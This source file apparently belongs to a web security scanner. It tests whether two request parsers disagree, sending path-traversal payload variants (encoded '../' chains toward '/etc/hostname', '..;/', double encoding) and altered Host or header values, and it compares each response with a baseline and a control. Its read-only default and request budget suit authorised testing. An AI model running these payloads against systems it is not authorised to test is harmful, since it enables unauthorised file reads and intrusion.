// Two readers of one path, host or header measured apart, and the form on which they differ.
// base_input: point=<id>, kind=layer|path|host|header (host: a header point, as header:X-Forwarded-Host), a=<first reader value>, b=<second value>;
// optional depth=8, allow-write=1, hdr=Name: value. Verdict: confirmed, not_shown or open.
fn queue_requests(target, wordlists) {
    let lines = atk_lines(target.base_input);
    let req0 = atk_apply_hdrs(target.req, lines);
    let method = atk_req_method(req0);
    if !atk_read_ok(req0, lines) && !atk_has(lines, "allow-write") {
        throw "readers: " + method + " would change state; only read methods are sent";
    }
    let kind = atk_opt(lines, "kind", "layer");
    if !(kind in ["layer", "path", "host", "header"]) {
        throw "readers: kind must be layer, path, host or header, got " + kind;
    }
    let point = atk_point(req0, lines);
    let value = atk_point_value(req0, point);
    if value == () { throw "readers: point " + point + " has no value"; }
    if point != "" && atk_whole_doc(value) {
        print(json_encode(#{ verdict: "open", reason: "point " + point + " is the whole GraphQL document; pick an argument point from fuzz-params list (ids like ...>graphql:/field/arg)", sent: 0, unsent: [], next: atk_next("fuzz-params", "list") }));
        return;
    }
    let a = atk_opt(lines, "a", if kind == "layer" { "/media" } else if kind == "path" { "report.pdf" } else { "" });
    let b = atk_opt(lines, "b", if kind == "layer" { "/billing" } else if kind == "path" { "/etc/hostname" } else { "" });
    if a == "" || b == "" { throw "readers: base_input needs a=<value> and b=<value>"; }
    let depth = parse_int(atk_opt(lines, "depth", "8"));
    let max = 20;
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, max_retries_per_request: 0, timeout: 40 });
    engine.set_state("sent", 0);

    let b1 = atk_send(engine, req0, "baseline");
    let b2 = atk_send(engine, req0, "baseline");
    if b1.status == 0 || b2.status == 0 { return finish(engine, "open", "no response from the endpoint", "not_shown", [], []); }
    if atk_block(http_body(b1.response)) { return finish(engine, "open", "baseline is a filter block page", "not_shown", [], []); }
    if !atk_same(b1, b2, "", "") { return finish(engine, "open", "baseline differs between two identical requests", "not_shown", [], []); }

    // The second reader's proof: a response unlike the baseline and unlike the missing control.
    let unsent = [];
    let proof = ();
    let proof_name = "";
    if kind == "layer" || kind == "path" {
        let b_rel = b;
        if b_rel.starts_with("/") { b_rel = b_rel.sub_string(1); }
        let miss = "no-such-target-" + randstr(6, false);
        let forms = [];
        if kind == "layer" {
            let forms_raw = [
                a + "/../" + b_rel,
                a + "/..%2f" + b_rel,
                a + "/%2e%2e%2f" + b_rel,
                a + "/%2e%2e/" + b_rel,
                a + "/..%252f" + b_rel,
                a + "/%252e%252e%252f" + b_rel,
                a + "/....//" + b_rel,
                a + "/..;/" + b_rel,
                a + "/..\\" + b_rel,
                a + "%2f..%2f" + b_rel
            ];
            for f in forms_raw { forms.push(f); }
        } else {
            let up = "";
            for i in 0..depth { up += "../"; }
            let raw_forms = [
                up + b_rel,
                up.replace("../", "..%2f") + b_rel,
                up.replace("../", "%2e%2e%2f") + b_rel,
                up.replace("../", "..%252f") + b_rel,
                up.replace("../", "%252e%252e%252f") + b_rel,
                up.replace("../", "....//") + b_rel,
                up.replace("../", "..;/") + b_rel,
                up.replace("../", "..\\") + b_rel,
                a + "/" + up + b_rel
            ];
            for f in raw_forms { forms.push(f); }
        }
        // The known served value (path kind) or baseline page is the accepted control.
        let missing_val = if kind == "path" { a + "-" + miss } else { a + "/../" + miss };
        let ctrl = atk_send(engine, http_insert(req0, point, missing_val), "missing control");
        for f in forms {
            if !atk_budget(engine, max) { unsent.push(f); continue; }
            let r = atk_send(engine, http_insert(req0, point, f), "reader form");
            let hit = differs_proof(r, b1, ctrl, f);
            if hit {
                let r2 = atk_send(engine, http_insert(req0, point, f), "reader form confirm");
                if differs_proof(r2, b1, ctrl, f) && same_page(r, r2, f) {
                    proof = f;
                    proof_name = kind + " join";
                    break;
                }
            }
        }
    } else if kind == "host" {
        let hdr = point.sub_string(point.index_of(":") + 1);
        let base_a = http_set_header(req0, hdr, a);
        let base_b = http_set_header(req0, hdr, b);
        let ctrl = atk_send(engine, http_set_header(req0, hdr, "no-such-host-" + randstr(6, false) + ".invalid"), "host control");
        let ra = atk_send(engine, base_a, "host a");
        let rb = atk_send(engine, base_b, "host b");
        if rb.status != 0 && !atk_block(http_body(rb.response)) && !atk_same(rb, ra, b, a) && !atk_same(rb, b1, b, "") && !atk_same(rb, ctrl, b, "") {
            if atk_budget(engine, max) {
                let rb2 = atk_send(engine, base_b, "host b confirm");
                if !atk_same(rb2, ra, b, a) && same_page(rb, rb2, b) {
                    proof = b;
                    proof_name = "host " + hdr;
                }
            }
        }
    } else {
        let hdr = point.sub_string(point.index_of(":") + 1);
        let ra = atk_send(engine, http_set_header(req0, hdr, a), "header a");
        let rb = atk_send(engine, http_set_header(req0, hdr, b), "header b");
        let ctrl = atk_send(engine, http_set_header(req0, hdr, atk_word(8)), "header control");
        if rb.status != 0 && !atk_block(http_body(rb.response)) && !atk_same(rb, ra, b, a) && !atk_same(rb, b1, b, "") && !atk_same(rb, ctrl, b, "") {
            if atk_budget(engine, max) {
                let rb2 = atk_send(engine, http_set_header(req0, hdr, b), "header b confirm");
                if !atk_same(rb2, ra, b, a) && same_page(rb, rb2, b) {
                    proof = b;
                    proof_name = "header " + hdr;
                }
            }
        }
    }
    if proof != () {
        return finish(engine, "confirmed", "the two readers disagree on " + proof_name + ": " + atk_short(`${proof}`, 120), "confirmed", unsent, []);
    }
    finish(engine, "not_shown", "no form changed the answer between the two readers", "not_shown", unsent, []);
}

fn handle_response(req, interesting) {}

fn differs_proof(r, base, ctrl, written) {
    if r.status == 0 { return false; }
    if atk_block(http_body(r.response)) { return false; }
    if atk_same(r, base, written, "") { return false; }
    if atk_same(r, ctrl, written, "") { return false; }
    // Status must be a success like the baseline, not an error/refusal page.
    if r.status >= 400 { return false; }
    let body = atk_plain(http_body(r.response), written, "");
    if body.trim() == "" { return false; }
    true
}

fn same_page(a, b, written) {
    a.status == b.status && atk_plain(http_body(a.response), written, "") == atk_plain(http_body(b.response), written, "")
}

fn finish(engine, verdict, reason, label, unsent, extra) {
    let next = atk_next("fuzz-params", "list");
    print(json_encode(#{
        verdict: verdict,
        reason: reason,
        sent: engine.state("sent"),
        unsent: unsent,
        next: next
    }));
    print(json_encode(#{
        verdict: verdict,
        reason: atk_short(reason, 28),
        sent: engine.state("sent"),
        unsent: unsent,
        next: next
    }));
}
